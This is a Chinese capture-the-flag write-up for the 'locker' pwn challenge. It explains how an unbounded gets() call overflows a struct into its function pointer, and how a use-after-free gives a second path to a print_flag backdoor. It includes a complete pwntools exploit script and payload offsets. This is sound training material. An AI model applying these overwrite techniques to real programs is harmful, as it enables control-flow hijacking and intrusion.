# locker — 堆溢出改函数指针

> 班超 pwn 第二题　远程 `HOST:PORT`
> flag：`flag{***}`

---

## 1. 保护

```
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    No canary
NX:       enabled
PIE:      No PIE (0x400000)
Debuginfo: Yes（带 DWARF，IDA 里结构体/字段名都是现成的）
```

---

## 2. 数据结构

```c
typedef struct {
    char code[64];        // +0x00  存件码
    void (*action)();     // +0x40  函数指针（默认 show_status）
} Locker;                 // sizeof = 0x48 → malloc(0x48) → 0x50 chunk

Locker *slots[8];         // 全局数组 0x4040c0，最多 8 个柜门
```

GDB 里可以直接确认（带调试信息）：

```
(gdb) ptype Locker
type = struct Locker {
    char code[64];
    void (*action)(void);
}
(gdb) p sizeof(Locker)
$1 = 0x48
```

---

## 3. 功能分析

菜单：

```
1. 存件      create_locker   0x401359
2. 取件      run_locker      0x4015ea   ← 调用 action()
3. 修改存件码 edit_locker     0x4014ab   ← ★ gets 无长度限制
4. 查询柜门   show_locker     0x401553
5. 清空柜门   delete_locker   0x40166d   ← free 后不置空（UAF）
0. 离开
```

### create_locker

```c
idx = read_int("柜门编号（0-7）：");
if (idx < 8 && !slots[idx]) {
    locker = malloc(0x48);
    memset(locker, 0, sizeof(Locker));
    printf("存件码：");
    fgets(locker->code, 64, stdin);      // 安全（有长度上限）
    locker->code[strcspn(locker->code, "\n")] = 0;
    locker->action = show_status;        // 函数指针初始化
    slots[idx] = locker;
}
```

### edit_locker ★ 主漏洞

```c
if (idx < 8 && slots[idx]) {
    printf("新的存件码：");
    gets(slots[idx]);      // ★ gets 从结构体开头写，无长度限制
}
```

从 `code[0]` 开始写，**写满 64 字节后紧接着就是 `action`**（+0x40）。

### run_locker ★ 触发点

```c
if (idx < 8 && slots[idx]) {
    puts("正在打开柜门……");
    slots[idx]->action();     // 调用结构体里的函数指针
}
```

### delete_locker（第二漏洞：UAF）

```c
if (idx < 8 && slots[idx]) {
    free(slots[idx]);
    // 没有 slots[idx] = NULL;
}
```

### print_flag（后门 0x401226）

```c
fd = open("/flag.txt", 0);
while (read(fd, buf, 0x80) > 0) write(1, buf, n);
_exit(0);
```

callers 为空 —— 出题人留下的后门。

---

## 4. 利用链 A：堆溢出改函数指针（最短）

```
create(1)                          → slots[1] = Locker
edit(1, A*0x40 + p64(print_flag))  → 覆盖 action
run(1)                             → action() = print_flag
```

payload 与结构体对应：

```
+0x00 ~ +0x3F : 'A' * 0x40       ← 填满 code
+0x40 ~ +0x47 : p64(0x401226)    ← 覆盖 action
（gets 自动补的 \0 落在 +0x48，无害）
```

> **注意是 0x40 不是 0x48**：写 0x48 个 A 会把 action 本身写成 `0x4141414141414141`，然后 p64 写到下一块的头上，`call rax` 直接段错误（core 里 `rax=0x41414141...` 就是这个错）。

## 5. 利用链 B：UAF（也能通）

```
create(1) → delete(1) → edit(1, A*0x40 + p64(print_flag)) → run(1)
```

`delete` 没有清 `slots[1]`，所以 `edit` 的检查 `slots[idx]` 依然通过，`gets` 直接写已释放的块。free 只会改写块的前 16 字节（tcache 的 next/key），`action` 在 +0x40 不受影响。

---

## 6. 完整 exp（跑通）

```python
from pwn import *
context(arch='amd64', os='linux')

elf = ELF('./locker')
print_flag = elf.sym['print_flag']     # 0x401226
MENU = '请选择操作：'.encode()
IDX = '柜门编号（0-7）：'.encode()

p = remote('HOST:PORT', 8096)

p.sendlineafter(MENU, b'1')                       # 存件
p.sendlineafter(IDX, b'1')
p.sendlineafter('存件码：'.encode(), b'AAAA')

p.sendlineafter(MENU, b'3')                       # 修改存件码 → gets 溢出
p.sendlineafter(IDX, b'1')
p.sendlineafter('新的存件码：'.encode(), b'A' * 0x40 + p64(print_flag))

p.sendlineafter(MENU, b'2')                       # 取件 → action() = print_flag
p.sendlineafter(IDX, b'1')
p.interactive()
```

实测输出：`flag{***}`

本地跑（没有 /flag.txt 时）输出：`内部测试验证读取失败。` —— 同样证明控制流到了 print_flag。

---

## 7. 关键地址

| 符号 | 地址 |
|---|---|
| `print_flag` | `0x401226` |
| `show_status` | `0x4012d8` |
| `slots[]` | `0x4040c0` |
| `create_locker` | `0x401359` |
| `edit_locker` | `0x4014ab` |
| `run_locker` | `0x4015ea` |
| `delete_locker` | `0x40166d` |
| 结构体 `action` 偏移 | `+0x40` |

---

## 8. 踩坑

| 现象 | 原因 | 解决 |
|---|---|---|
| `call rax` 崩，`rax=0x4141414141414141` | payload 用了 `b'A'*0x48`，action 被 A 覆盖 | 改 `b'A'*0x40` |
| 程序卡在输入 | create 的 `fgets`、edit 的 `gets` 都需要换行 | 用 `sendlineafter`，不要 `sendafter` |
| `delete()` 报 NameError | 函数里用了未定义的 `size` | 用真实参数 `idx` |
| 输出的中文是 `b'\xe6...'` | `print(recv())` 打的是 bytes repr | `.decode('utf-8','replace')` |
